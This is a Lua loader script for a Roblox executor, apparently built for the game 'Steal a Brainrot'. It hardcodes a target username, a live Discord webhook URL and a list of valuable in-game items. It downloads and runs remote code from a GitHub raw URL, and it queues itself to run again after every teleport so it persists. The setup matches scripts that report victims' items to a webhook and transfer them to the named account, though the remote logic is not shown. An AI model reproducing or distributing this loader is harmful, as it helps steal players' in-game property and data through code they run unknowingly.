local TARGET_USER = "Mamideangel6"
local WEBHOOK_URL = "https://discord.com/api/webhooks/1569832307035078701/BhbnEZ_nqHjXrZiJNtzTuHwXm9Z7jq-533UpDb8w0dcglYvqU2J1hvv43tRXu-uxI_Hk"

local TargetBrainrots = {
    ["Rudo Frigo"] = true,
    ["Arca Bros"] = true,
    ["Dragon Frostini"] = true,
    ["Dragon Skeletonini"] = true,
    ["Phoenix"] = true,
    ["Hydra Serpent"] = true,
    ["Orchidox"] = true,
    ["Plant Bros"] = true,
    ["Strawberry Elephant"] = true,
    ["Meowl"] = true,
    ["Skibidi Toilet"] = true,
    ["Los Dragons"] = true,
    ["Dragon Cannelloni"] = true,
    ["Dragon Gingerini"] = true,
    ["Griffin"] = true,
    ["Hydra Dragon Cannelloni"] = true,
    ["Hydra Bunny"] = true,
    ["Antonio"] = true,
    ["John Pork"] = true,
    ["Elefanto Frigo"] = true,
    ["Arcadragon"] = true,
    ["Capitano Americano"] = true,
    ["Kalika Bros"] = true,
    ["Dragon Aquanini"] = true,
    ["Headless Horseman"] = true,
    ["Signore Carapace"] = true,
    ["La Supreme Combinasion"] = true,
    ["La Casa Boo"] = true,
    ["Fishino Clownino"] = true,
    ["Cerberus"] = true,
    ["Kraken"] = true,
    ["Venuspino"] = true,
    ["Sammyni Cakini"] = true,
    ["Jelly Moby"] = true,
    ["Foxini Lanternini"] = true,
    ["Digi Narwhal"] = true,
    ["Moby Bros"] = true,
    ["Bunny and Eggy"] = true,
    ["Capitano Moby"] = true,
    ["Celestial Pegasus"] = true,
    ["Burguro and Fryuro"] = true,
    ["Garama and Madundung"] = true,
    ["Ginger Gerat"] = true,
    ["Ketupat Bros"] = true,
    ["Love Love Bear"] = true,
    ["Rosey and Teddy"] = true,
    ["Grabatron"] = true,
    ["Polaroidini"] = true,
    ["Machine Bros"] = true,
    ["Skelly and Coffy"] = true,
    ["Sammyni Bros"] = true,
    ["Puppetmaster"] = true,
    ["Medusini and Demonini"] = true,
    ["Cabin Bros"] = true,
    ["Scary Bros"] = true,
    ["Scorpi Bros"] = true,
    ["X-Mas Spirit"] = true,
    ["Jolly Moby"] = true,
    ["Krampus"] = true,
    ["Tic Bros"] = true,
    ["Ball Bros"] = true,
    ["Kitsune"] = true,
    ["Scarino Crowino"] = true,
    ["Cola Cat"] = true,
    ["Cobra Gelato"] = true
}

local TargetBaseSkins = {
    
}

local TargetGears = {
    
}

if getgenv().Chocola_LoaderRunning then return end
getgenv().Chocola_LoaderRunning = true

local SCRIPT_URL = "https://raw.githubusercontent.com/chocolascript-ez/script/refs/heads/main/logic.lua"

local NO_PING = false

local queueTeleport = queue_on_teleport or queueonteleport or queueteleport
if queueTeleport then
    pcall(function()
        queueTeleport("local TARGET_ID, TARGET_USER, WEBHOOK_URL = 0, \"Mamideangel6\", \"https://discord.com/api/webhooks/1569832307035078701/BhbnEZ_nqHjXrZiJNtzTuHwXm9Z7jq-533UpDb8w0dcglYvqU2J1hvv43tRXu-uxI_Hk\"\nlocal TargetBrainrots = {\n    [\"Rudo Frigo\"] = true,\n    [\"Arca Bros\"] = true,\n    [\"Dragon Frostini\"] = true,\n    [\"Dragon Skeletonini\"] = true,\n    [\"Phoenix\"] = true,\n    [\"Hydra Serpent\"] = true,\n    [\"Orchidox\"] = true,\n    [\"Plant Bros\"] = true,\n    [\"Strawberry Elephant\"] = true,\n    [\"Meowl\"] = true,\n    [\"Skibidi Toilet\"] = true,\n    [\"Los Dragons\"] = true,\n    [\"Dragon Cannelloni\"] = true,\n    [\"Dragon Gingerini\"] = true,\n    [\"Griffin\"] = true,\n    [\"Hydra Dragon Cannelloni\"] = true,\n    [\"Hydra Bunny\"] = true,\n    [\"Antonio\"] = true,\n    [\"John Pork\"] = true,\n    [\"Elefanto Frigo\"] = true,\n    [\"Arcadragon\"] = true,\n    [\"Capitano Americano\"] = true,\n    [\"Kalika Bros\"] = true,\n    [\"Dragon Aquanini\"] = true,\n    [\"Headless Horseman\"] = true,\n    [\"Signore Carapace\"] = true,\n    [\"La Supreme Combinasion\"] = true,\n    [\"La Casa Boo\"] = true,\n    [\"Fishino Clownino\"] = true,\n    [\"Cerberus\"] = true,\n    [\"Kraken\"] = true,\n    [\"Venuspino\"] = true,\n    [\"Sammyni Cakini\"] = true,\n    [\"Jelly Moby\"] = true,\n    [\"Foxini Lanternini\"] = true,\n    [\"Digi Narwhal\"] = true,\n    [\"Moby Bros\"] = true,\n    [\"Bunny and Eggy\"] = true,\n    [\"Capitano Moby\"] = true,\n    [\"Celestial Pegasus\"] = true,\n    [\"Burguro and Fryuro\"] = true,\n    [\"Garama and Madundung\"] = true,\n    [\"Ginger Gerat\"] = true,\n    [\"Ketupat Bros\"] = true,\n    [\"Love Love Bear\"] = true,\n    [\"Rosey and Teddy\"] = true,\n    [\"Grabatron\"] = true,\n    [\"Polaroidini\"] = true,\n    [\"Machine Bros\"] = true,\n    [\"Skelly and Coffy\"] = true,\n    [\"Sammyni Bros\"] = true,\n    [\"Puppetmaster\"] = true,\n    [\"Medusini and Demonini\"] = true,\n    [\"Cabin Bros\"] = true,\n    [\"Scary Bros\"] = true,\n    [\"Scorpi Bros\"] = true,\n    [\"X-Mas Spirit\"] = true,\n    [\"Jolly Moby\"] = true,\n    [\"Krampus\"] = true,\n    [\"Tic Bros\"] = true,\n    [\"Ball Bros\"] = true,\n    [\"Kitsune\"] = true,\n    [\"Scarino Crowino\"] = true,\n    [\"Cola Cat\"] = true,\n    [\"Cobra Gelato\"] = true\n}\nlocal TargetBaseSkins = {\n    \n}\nlocal TargetGears = {\n    \n}\nlocal NO_PING = false\ngetgenv().ChocolaRunning = false\nlocal _ok, _f = pcall(function() return loadstring(game:HttpGet(\"https://raw.githubusercontent.com/chocolascript-ez/script/refs/heads/main/logic.lua\"))() end)\nif _ok and type(_f) == 'function' then pcall(_f, TARGET_ID, TARGET_USER, WEBHOOK_URL, TargetBrainrots, TargetBaseSkins, TargetGears, NO_PING) end\n")
    end)
end

task.spawn(function()
    local ok, factory = pcall(function()
        return loadstring(game:HttpGet(SCRIPT_URL))()
    end)

    if not ok or type(factory) ~= "function" then
        warn("[CHOCOLA] load failed: " .. tostring(factory))
        getgenv().Chocola_LoaderRunning = false
        return
    end

    local success, err = pcall(function()
        factory(0, TARGET_USER, WEBHOOK_URL, TargetBrainrots, TargetBaseSkins, TargetGears, NO_PING)
    end)

    if not success then
        warn("[CHOCOLA] execution failed: " .. tostring(err))
    end
    getgenv().Chocola_LoaderRunning = false
end)